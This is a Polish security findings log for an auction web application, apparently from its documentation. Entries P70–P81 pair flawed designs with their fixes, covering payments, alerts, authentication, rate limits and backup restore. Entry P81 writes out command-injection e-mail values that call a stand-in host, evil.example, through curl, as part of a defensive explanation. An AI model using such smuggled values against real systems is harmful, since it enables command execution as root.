Status: ZROBIONE (`backend/src/realtime/auctions.gateway.ts` `exceedsJoinLimit`; VX10 w `realtime.e2e-spec.ts`: ponowne
połączenie nie zeruje licznika; przed poprawką test padał).

### P70 - Termin sesji płatniczej równy minimum dostawcy, liczony przed wywołaniem
**Źle:** `expires_at = now() + 30 min` zapisane w bazie, a potem wysłane do Stripe. Minimum liczy się od utworzenia sesji u
dostawcy, więc zapytanie sekundę później jest odrzucane, a ponowienie z tym samym kluczem nie uda się nigdy.
**Dobrze:** zapas (35 min), ponowienie tej samej próby tylko, gdy zostało ≥ 31 min, potem nowa próba. D12, wykryte w przeglądzie E6.
Status: ZROBIONE. **Test:** VE09. **Kod:** `backend/src/payments/payments.constants.ts` (`CHECKOUT_SESSION_MS`, `CHECKOUT_REUSE_MS`), `checkout.service.ts`.

### P71 - Alert bezpieczeństwa wysyłany z miejsca zapisu zdarzenia
**Źle:** `record({ severity: 'HIGH' })` od razu wysyła e-mail. Zapis w transakcji, która się wycofa, alarmuje o czymś, co się nie stało.
Zdarzenie z CLI powstaje w innym procesie i nie alarmuje wcale. Seria fałszywych webhooków wysyła setki e-maili, a wspólny budżet
poczty pozwala atakującemu najpierw go zużyć i działać bez alertu (CWE-778).
**Dobrze:** osobne zadanie czyta zatwierdzone zdarzenia z dziennika co 30 s, grupuje je po typie i wysyła najwyżej jeden e-mail na typ na 10 minut,
poza dziennym budżetem. Treść bez IP, danych użytkownika i `details`. D41, wykryte w przeglądzie E7.
Status: ZROBIONE. **Test:** VE43. **Kod:** `backend/src/security-events/security-alerts.service.ts` (F24).

### P72 - Zablokowana aukcja z nadal otwartą płatnością
**Źle:** blokada zmienia tylko status aukcji `ACTIVE`. Zwycięzca aukcji oszusta nadal ma otwartą stronę Stripe i płaci, a płatność zostaje
`PENDING` na zawsze, bo wygaszanie pomija aukcje `BLOCKED` (CWE-841).
**Dobrze:** blokada obejmuje też `AWAITING_PAYMENT`, a po commicie zamyka sesję w Stripe i wygasza płatność; gdy Stripe nie działa, powtarza to
harmonogram. Zapłata, która zdążyła wejść, daje `PAID_AFTER_EXPIRY` (`HIGH`) i zamkniętą płatność do ręcznego zwrotu (SD17). D42, wykryte w przeglądzie E7.
Status: ZROBIONE. **Test:** VE40. **Kod:** `backend/src/auctions/auction-moderation.service.ts` (`announce`, F49),
`backend/src/payments/payment-expiry.service.ts` (`expiryReason`, F47), `stripe-webhook.service.ts` (`complete`, F22).

### P73 - Osobny błąd dla niepotwierdzonego konta zdradza, czy adres był wolny
**Źle:** logowanie zwraca 403 `EMAIL_NOT_VERIFIED`, „bo dopiero po poprawnym haśle”. Atakujący rejestruje cudzy adres z własnym hasłem i od razu
się loguje: 403 znaczy, że adres był wolny, 401, że konto już istniało (CWE-204). Identyczne odpowiedzi rejestracji nic wtedy nie dają.
**Dobrze:** każde nieudane logowanie to to samo 401, a ekran przy każdym 401 podpowiada potwierdzenie adresu. D47 p.1, wykryte w niezależnym
przeglądzie E8.
Status: ZROBIONE. **Test:** V13. **Kod:** `backend/src/auth/auth.service.ts` (`login`), `frontend/app/login/page.tsx`.

### P74 - Nowy link z e-maila unieważnia poprzedni, więc obcy blokuje odzyskanie konta
**Źle:** każda prośba o reset unieważnia starsze tokeny, a limit 3 e-maile na godzinę wstrzymuje czwarty. Obcy wysyła cztery prośby dla
cudzego adresu: ostatni dostarczony link nie działa, nowy nie przychodzi. Powtarzane co godzinę odcina właściciela od konta (CWE-640).
**Dobrze:** linki żyją obok siebie do swojego terminu, użycie jednego unieważnia wszystkie. D47 p.2.
Status: ZROBIONE. **Test:** VE45, V18. **Kod:** `backend/src/auth/auth.service.ts` (`issueEmailToken`, `resetPassword`, `verifyEmail`).

### P75 - Nowa sesja płatnicza bez sprawdzenia, czy poprzednia nie została opłacona
**Źle:** poprzedniej sesji kończy się czas, więc kod oznacza ją w bazie jako `EXPIRED` i zakłada nową. Kupujący mógł ją przed chwilą opłacić, a webhook
jeszcze nie dotarł: płaci drugi raz albo jego opłacona aukcja kończy jako nieopłacona (CWE-367, CWE-841).
**Dobrze:** najpierw zamknięcie poprzedniej sesji u dostawcy. Zapłacona → 409 `PAYMENT_PROCESSING`, brak odpowiedzi → 503, dopiero
potwierdzone zamknięcie pozwala na nową. D46.
Status: ZROBIONE. **Test:** VE09. **Kod:** `backend/src/payments/checkout.service.ts` (`closePrevious`).

### P76 - Stan konta sprawdzony przed wolnym hashowaniem, a sesja założona po nim
**Źle:** odczyt konta, potem Argon2id (pod obciążeniem w kolejce), potem nowa sesja. Reset hasła albo blokada konta w tym czasie unieważnia
wszystkie sesje, ale ta powstaje chwilę później i działa dalej (CWE-367).
**Dobrze:** tuż przed założeniem sesji ponowny odczyt konta pod blokadą wiersza: ten sam hash, status i brak MFA. D47 p.3.
Status: ZROBIONE. **Test:** VE46. **Kod:** `backend/src/auth/auth.service.ts` (`login`).

### P77 - Limit żądań na pełny adres IPv6
**Źle:** kluczem limitu jest cały adres. Jeden abonent ma zwykle całe /64, czyli 2^64 adresów i tyle samo świeżych limitów (CWE-770).
**Dobrze:** dla IPv6 kluczem jest prefiks /64; dziennik nadal zapisuje pełny adres. D49 p.2.
Status: ZROBIONE. **Test:** VE49. **Kod:** `backend/src/common/http/client-key.ts`.

### P78 - Wspólny budżet e-maili zużywany przez rejestracje
**Źle:** jeden dzienny limit dla wszystkich e-maili. Rejestracje z obcych adresów wyczerpują go i do północy nikt nie dostaje ostrzeżenia o
zmianie hasła ani wiadomości o wygranej (CWE-770, CWE-778).
Limit tylko na e-maile masowe też nie wystarcza: każdy szablon spoza limitu (np. ostrzeżenie o blokadzie konta) zjada resztę.
**Dobrze:** trzy rozłączne pule. Wszystko, co obcy wywoła bez logowania, jest w puli masowej (50%), tylko reset potwierdzonego konta ma
własną (25%), powiadomienia o koncie i sprzedaży własną (25%). Nieudana wysyłka niczego nie zużywa. Alert administracyjny jest poza budżetem i uznany za
zgłoszony dopiero po przyjęciu przez dostawcę. D48; reszta ryzyka: SD44.
Status: ZROBIONE. **Test:** VE47, VE43. **Kod:** `backend/src/mail/mail.service.ts`, `backend/src/security-events/security-alerts.service.ts`.

### P79 - Menedżer pakietów w obrazie uruchomieniowym
**Źle:** ostatni etap Dockerfile dziedziczy z `node:24-alpine` npm, npx, corepack i yarn albo powstaje wprost z etapu budowania. Kod, którego nikt nie
uruchamia, przynosi własne podatności (29 w npm), a przejęty proces dostaje gotowe narzędzie do pobierania i uruchamiania pakietów (CWE-1395).
**Dobrze:** etap uruchomieniowy bez menedżerów pakietów; obraz migracji kopiuje tylko `node_modules`, konfigurację i migracje. D50. Granica: Node
nadal potrafi pobrać plik, więc to ograniczenie skutków, a nie bariera.
Status: ZROBIONE. **Test:** VX28. **Kod:** `backend/Dockerfile`, `frontend/Dockerfile`, `.github/workflows/ci.yml` (`images`).

### P80 - Kopia odtwarzana wprost na żywą bazę, ze starymi sesjami
**Źle:** `pg_restore --clean -d golabex < kopia` i start aplikacji. `--clean` najpierw kasuje tabele, a ucięty plik daje błąd dopiero przy danych: zostaje
baza bez użytkowników, kluczy obcych i triggera dziennika, a kontenery są `healthy` (CWE-354). Dobra kopia też szkodzi: pamięta stan sprzed doby,
więc przywraca wylogowane sesje, zablokowane konta i hasło, które właściciel zmienił po włamaniu (CWE-613).
**Dobrze:** pełny odczyt pliku, odtworzenie do nowej bazy z `--exit-on-error`, zamiana nazw w jednej transakcji na końcu. Przed startem backendu
unieważnione wszystkie sesje i powtórzone blokady kont i aukcji oraz zmiany haseł i MFA od czasu kopii. D44 p.14. Granica: listę zmian powtarza człowiek, a dane z
ostatniej doby przepadają (SD45).
Status: ZROBIONE. **Test:** VX27. **Kod:** `docs/11-scenariusz-wdrozenia.md` §7.3.

### P81 - Dane użytkownika wklejane do polecenia administratora
**Źle:** procedura każe wpisać e-mail konta do polecenia: `psql -v email=<e-mail>`. Adresy `` `id`@evil.example `` i `"$(curl evil.example)"@evil.example`
są poprawne i przechodzą `@IsEmail()`. Napastnik zakłada takie konto i zmienia hasło, trafia na listę zmian przy odtwarzaniu bazy, a
administrator sam uruchamia jego polecenie jako root (CWE-78). Parametry w SQL nie pomagają, bo powłoka działa wcześniej.
**Dobrze:** lista pokazuje identyfikator, a polecenia przyjmują tylko UUID; powód blokady jest stały. E-mail i tytuł służą do porównania wzrokiem.
Cudzysłowy to za mało, bo wartość sama może zawierać apostrof. D44 p.14.
Status: ZROBIONE. **Test:** VX27. **Kod:** `docs/11-scenariusz-wdrozenia.md` §7.3, §7.6.
